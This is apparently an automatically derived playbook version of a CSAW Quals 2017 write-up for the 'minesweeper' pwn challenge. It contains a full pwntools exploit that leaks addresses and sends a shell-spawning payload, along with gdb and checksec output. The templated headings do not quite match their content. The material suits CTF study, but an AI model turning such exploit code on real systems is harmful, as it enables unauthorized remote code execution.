# minesweeper (pwn-500)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-87D65B14050BFB21`
> Repository: ByteBandits/writeups
> Original path: csaw-quals-2017/pwn/minesweeper/sudhackar/README.md
> Source: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/csaw-quals-2017/pwn/minesweeper/sudhackar/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** CSAW Quals 2017
**Difficulty:** 

## Description

Public csaw quals 2017 write-up for minesweeper (pwn-500).

## Concept

Reproduce the documented solution for minesweeper (pwn-500) and recover the flag.

## Objective

Reproduce the documented solution for minesweeper (pwn-500) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 0/4 snippets parsed; none executed.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

netcat, python, pwntools, gdb, checksec, file, john

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
file minesweeper
minesweeper: ELF 32-bit LSB executable, Intel 80386, version 1 (GNU/Linux), statically linked, stripped
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
cp minesweeper upx
upx -d upx
                       Ultimate Packer for eXecutables
                          Copyright (C) 1996 - 2013
UPX 3.91        Markus Oberhumer, Laszlo Molnar & John Reiser   Sep 30th 2013

        File size         Ratio      Format      Name
   --------------------   ------   -----------   -----------
     13132 <-      7936   60.43%  netbsd/elf386  upx

Unpacked 1 file.
file upx
upx: ELF 32-bit LSB executable, Intel 80386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, for GNU/Linux 2.6.32, BuildID[sha1]=90ec16e6be18b19942bf2952db17a7c1ed3ca482, stripped
checksec upx
    Arch:     i386-32-little
    RELRO:    No RELRO
    Stack:    No canary found
    NX:       NX disabled
    PIE:      No PIE (0x8048000)
    RWX:      Has RWX segments
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
nc 127.0.0.1 31337

Hi. Welcome to Minesweeper. Please select an option:
1) N (New Game)
2) Initialize Game(I)
3) Q (Quit)
I
Please enter in the dimensions of the board you would like to set in this format: B X Y
B 10 10
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** Program received signal SIGSEGV, Segmentation fault.
0x08049855 in ?? ()
LEGEND: STACK | HEAP | CODE | DATA | RWX | RODATA
[────────────────────────────────────REGISTERS─────────────────────────────────────]
*EAX  0x61616176 ('vaaa')
*EBX  0x0
*ECX  0x4
*EDX  0x61616177 ('waaa')
 EDI  0xf76f8000 (_GLOBAL_OFFSET_TABLE_) ◂— mov    al, 0x1d /* 0x1b1db0 */
*ESI  0xf76f8000 (_GLOBAL_OFFSET_TABLE_) ◂— mov    al, 0x1d /* 0x1b1db0 */
*EBP  0xffcc5908 —▸ 0xffcc5948 —▸ 0xffcc5998 —▸ 0xffcc59e8 ◂— ...
*ESP  0xffcc58f0 ◂— 0x0
*EIP  0x8049855 ◂— mov    dword ptr [eax + 8], edx
[──────────────────────────────────────DISASM──────────────────────────────────────]
 ► 0x8049855    mov    dword ptr [eax + 8], edx
   0x8049858    mov    eax, dword ptr [ebp + 8]
   0x804985b    mov    eax, dword ptr [eax + 8]
   0x804985e    mov    edx, dword ptr [ebp - 0x10]
   0x8049861    mov    dword ptr [eax + 4], edx
   0x8049864    mov    eax, dword ptr [stderr]       
   0x8049869    push   eax
   0x804986a    push   9
   0x804986c    push   1
   0x804986e    push   0x804a87c
   0x8049873    call   fwrite@plt                    
[──────────────────────────────────────STACK─────────────────

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** 0x8f90000  0x8f91000 rwxp     1000 0      [heap]

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```python
from pwn import *

context(arch='i386', os='linux', log_level='info')

s = remote('pwn.chal.csaw.io',7478)

for _ in xrange(5):
    s.recvline()
s.sendline("N")
for _ in xrange(4):
    s.recvline()
s.sendline("V")
s.recvline()
r = s.recv(144)
print len(r)
stack = u32(r[91:95])
success(hex(stack))
s.sendline("Q")
for _ in xrange(5):
    s.recvline()
s.sendline('I')
s.recvline()
s.sendline("B 4 4")
for _ in xrange(20):
    s.recvline()
s.sendline('X'*16)
for _ in xrange(12):
    s.recvline()
s.sendline('N')
for _ in xrange(4):
    s.recvline()
s.sendline('V')
s.recvline()
r = s.recv(0x20)
heap = u32(r[15:19])
success(hex(heap))
sleep(5)
for _ in xrange(5):
    s.recvline()
for _ in xrange(5):
    s.recvline()
s.sendline("Q")
for _ in xrange(5):
    s.recvline()
s.sendline('I')
s.recvline()
s.sendline("B 20 20")
for _ in xrange(20):
    s.recvline()

payload = '\xeb\x06'+'X'*4+'\x90'*2+asm('mov ebp,0x4')+asm(pwnlib.shellcraft.i386.linux.dupsh())
payload += 'X'*(400-len(payload)-24)
payload += p32(stack-47-8)+p32(heap+12)+'X'*16

s.sendline(payload)
s.interactive()
```

## Source

- Repository: `ByteBandits/writeups`
- Path: `csaw-quals-2017/pwn/minesweeper/sudhackar/README.md`
- Commit: `dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778`
- URL: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/csaw-quals-2017/pwn/minesweeper/sudhackar/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
